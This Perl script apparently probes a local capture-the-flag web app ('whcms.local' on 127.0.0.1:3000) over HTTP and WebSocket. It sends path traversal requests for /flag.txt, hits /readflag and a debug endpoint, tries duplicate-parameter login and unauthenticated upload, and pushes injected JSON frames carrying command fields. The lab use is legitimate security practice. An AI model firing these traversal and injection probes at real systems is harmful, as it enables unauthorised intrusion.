use strict;
use warnings;
use IO::Socket::INET;
use IO::Select;

sub esc {
  my ($s) = @_;
  $s = "" unless defined $s;
  $s =~ s/\\/\\\\/g;
  $s =~ s/"/\\"/g;
  $s =~ s/\r/\\r/g;
  $s =~ s/\n/\\n/g;
  $s =~ s/\t/\\t/g;
  $s =~ s/([[:cntrl:]])/sprintf("\\u%04x", ord($1))/eg;
  return $s;
}

sub http_req {
  my ($label, $method, $path, $body, $ctype) = @_;
  my $s = IO::Socket::INET->new(PeerAddr=>"127.0.0.1", PeerPort=>3000, Proto=>"tcp", Timeout=>4);
  if (!$s) { print "{\"label\":\"$label\",\"error\":\"".esc("$!")."\"}\n"; return; }
  $s->autoflush(1);
  $body = "" unless defined $body;
  $ctype ||= "text/plain";
  print $s "$method $path HTTP/1.1\r\nHost: whcms.local\r\nConnection: close\r\nContent-Type: $ctype\r\nContent-Length: ".length($body)."\r\n\r\n$body";
  local $/;
  my $raw = <$s>;
  close $s;
  my ($status) = ($raw =~ /^HTTP\/\S+\s+(\d+)/);
  my $hit = ($raw =~ /(NHNC\{|local-test-flag|readflag|\/flag\.txt)/) ? 1 : 0;
  print "{\"label\":\"$label\",\"status\":\"".esc($status // "")."\",\"len\":".length($raw // "").",\"flag_hit\":$hit}\n";
}

sub read_exact {
  my ($sock, $n) = @_;
  my $buf = "";
  while (length($buf) < $n) {
    my $chunk = "";
    my $r = sysread($sock, $chunk, $n - length($buf));
    return undef unless defined($r) && $r > 0;
    $buf .= $chunk;
  }
  return $buf;
}

sub recv_frame {
  my ($sock, $timeout) = @_;
  my $sel = IO::Select->new($sock);
  return undef unless $sel->can_read($timeout);
  my $h = read_exact($sock, 2);
  return undef unless defined $h;
  my ($b1, $b2) = unpack("CC", $h);
  my $len = $b2 & 0x7f;
  if ($len == 126) {
    my $x = read_exact($sock, 2);
    return undef unless defined $x;
    $len = unpack("n", $x);
  } elsif ($len == 127) {
    return undef;
  }
  my $mask = "";
  if ($b2 & 0x80) {
    $mask = read_exact($sock, 4);
    return undef unless defined $mask;
  }
  my $data = read_exact($sock, $len);
  return undef unless defined $data;
  if (length($mask) == 4) {
    my @m = unpack("C4", $mask);
    my @d = unpack("C*", $data);
    for my $i (0..$#d) { $d[$i] ^= $m[$i % 4]; }
    $data = pack("C*", @d);
  }
  return $data;
}

sub send_frame {
  my ($sock, $text) = @_;
  my $len = length($text);
  my $mask = "Codx";
  my $hdr = $len < 126 ? pack("CC", 0x81, 0x80 | $len) : pack("CCn", 0x81, 0x80 | 126, $len);
  my @m = unpack("C4", $mask);
  my @d = unpack("C*", $text);
  for my $i (0..$#d) { $d[$i] ^= $m[$i % 4]; }
  print $sock $hdr . $mask . pack("C*", @d);
}

sub ws_probe {
  my ($label, $path) = @_;
  my $s = IO::Socket::INET->new(PeerAddr=>"127.0.0.1", PeerPort=>3000, Proto=>"tcp", Timeout=>4);
  if (!$s) { print "{\"label\":\"$label\",\"error\":\"".esc("$!")."\"}\n"; return; }
  $s->autoflush(1);
  print $s "GET $path HTTP/1.1\r\nHost: whcms.local\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n";
  my $hs = "";
  while ($hs !~ /\r\n\r\n/s) {
    my $chunk = "";
    my $r = sysread($s, $chunk, 1024);
    last unless defined($r) && $r > 0;
    $hs .= $chunk;
  }
  my @recv = ();
  my $r = recv_frame($s, 0.5);
  push @recv, $r if defined $r;
  for my $f (
    '{"type":"message","text":"trace-msg"}',
    '{"type":"process","name":"trace"}',
    '{"type":"debug","cmd":"/readflag","file":"/flag.txt"}',
    '{"note":"aaa "type":"process","name":"trace"}'
  ) {
    send_frame($s, $f);
    my $x = recv_frame($s, 0.5);
    push @recv, $x if defined $x;
  }
  close $s;
  print "{\"label\":\"$label\",\"handshake\":\"".esc(substr($hs, 0, 80))."\",\"recv\":[";
  for my $i (0..$#recv) { print "," if $i; print "\"".esc($recv[$i])."\""; }
  print "]}\n";
}

for my $p ("/", "/post/1", "/post/2", "/login", "/public-key", "/assets/realtime.js", "/flag.txt", "/readflag", "/debug", "/assets/..%2f..%2fflag.txt") {
  http_req("GET $p", "GET", $p, "");
}
http_req("POST /login duplicate", "POST", "/login?username=whale&password=x", "username=reader&password=readerpw", "application/x-www-form-urlencoded");
http_req("POST /upload unauth", "POST", "/upload", "username=whale&name=trace", "application/x-www-form-urlencoded");
ws_probe("WS /ws", "/ws");
ws_probe("WS /ws?debug", "/ws?debug=1&cmd=/readflag&file=/flag.txt");
